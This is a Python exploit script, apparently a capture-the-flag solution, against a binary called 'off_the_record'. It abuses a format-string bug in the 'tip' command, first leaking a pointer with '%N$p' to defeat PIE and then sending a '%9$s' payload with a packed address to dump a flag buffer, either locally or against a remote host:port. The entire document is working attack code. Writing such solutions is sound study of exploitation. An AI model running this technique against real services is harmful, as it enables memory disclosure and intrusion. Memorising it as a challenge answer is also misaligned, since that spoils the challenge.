#!/usr/bin/env python3
import argparse
import re
import socket
import struct
import subprocess
import sys
from pathlib import Path


DEFAULT_BINARY = Path(__file__).resolve().with_name("off_the_record")
MAIN_OFFSET = 0x11C0
FLAG_BUFFER_OFFSET = 0x42E0


class Tube:
    def __init__(self, proc=None, sock=None, pie_base=None):
        self.proc = proc
        self.sock = sock
        self.pie_base = pie_base

    def read_one(self) -> bytes:
        if self.sock:
            return self.sock.recv(1)
        return self.proc.stdout.read(1)

    def sendline(self, data: bytes) -> None:
        if self.sock:
            self.sock.sendall(data + b"\n")
        else:
            self.proc.stdin.write(data + b"\n")
            self.proc.stdin.flush()

    def read_until(self, marker: bytes) -> bytes:
        data = bytearray()
        while marker not in data:
            chunk = self.read_one()
            if not chunk:
                break
            data += chunk
        return bytes(data)


def connect(args: argparse.Namespace) -> Tube:
    if args.remote:
        host, port = args.remote.split(":", 1)
        sock = socket.create_connection((host, int(port)), timeout=8)
        return Tube(sock=sock)

    binary = args.binary.resolve()
    proc = subprocess.Popen(
        [str(binary)],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        cwd=binary.parent,
    )
    return Tube(proc=proc, pie_base=find_local_pie_base(proc.pid, binary))


def find_local_pie_base(pid: int, binary: Path) -> int:
    binary_path = str(binary)
    with open(f"/proc/{pid}/maps", "r", encoding="utf-8") as maps:
        for line in maps:
            if binary_path in line:
                start = line.split("-", 1)[0]
                return int(start, 16)
    raise RuntimeError(f"failed to find PIE base for {binary_path}")


def extract_pointer(output: bytes) -> int:
    match = re.search(rb"0x[0-9a-fA-F]+", output)
    if not match:
        raise RuntimeError("failed to find leaked pointer")
    return int(match.group(0), 16)


def leak_pointer_at(tube: Tube, index: int) -> int:
    tube.sendline(f"tip %{index}$p".encode())
    leak_output = tube.read_until(b"[anonymous]> ")
    sys.stdout.buffer.write(leak_output)
    return extract_pointer(leak_output)


def find_local_main_leak(tube: Tube) -> int:
    if tube.pie_base is None:
        raise RuntimeError("local PIE base is unavailable")

    start, stop = 100, 141
    payload = b"tip " + b" ".join(f"%{index}$p".encode() for index in range(start, stop))
    tube.sendline(payload)
    scan_output = tube.read_until(b"[anonymous]> ")
    sys.stdout.buffer.write(scan_output)

    printed = scan_output.split(b"[PRINTED]: ", 1)[-1].split(b"\n", 1)[0]
    for offset, value in enumerate(printed.split()):
        try:
            leaked = int(value, 16)
        except ValueError:
            continue
        index = start + offset
        if leaked == tube.pie_base + MAIN_OFFSET:
            print(f"[+] local main leak index: %{index}$p")
            return leaked

    raise RuntimeError("failed to locate local main leak in arguments 100..140")


def main() -> None:
    parser = argparse.ArgumentParser(description="Exploit off_the_record format string.")
    parser.add_argument("--binary", type=Path, default=DEFAULT_BINARY)
    parser.add_argument("--remote", help="Remote target as host:port")
    parser.add_argument(
        "--leak-index",
        type=int,
        help="Format-string argument index that leaks main. Defaults to 110 for remote; local runs auto-scan.",
    )
    args = parser.parse_args()

    tube = connect(args)
    sys.stdout.buffer.write(tube.read_until(b"[anonymous]> "))

    if args.leak_index:
        leaked_main = leak_pointer_at(tube, args.leak_index)
    elif args.remote:
        leaked_main = leak_pointer_at(tube, 110)
    else:
        leaked_main = find_local_main_leak(tube)

    pie_base = leaked_main - MAIN_OFFSET
    flag_buffer = pie_base + FLAG_BUFFER_OFFSET

    print(f"[+] leaked main: {leaked_main:#x}")
    print(f"[+] PIE base: {pie_base:#x}")
    print(f"[+] flag buffer: {flag_buffer:#x}")

    payload = b"%9$sAAAA" + struct.pack("<Q", flag_buffer)
    tube.sendline(b"tip " + payload)
    flag_output = tube.read_until(b"[anonymous]> ")
    sys.stdout.buffer.write(flag_output)


if __name__ == "__main__":
    main()
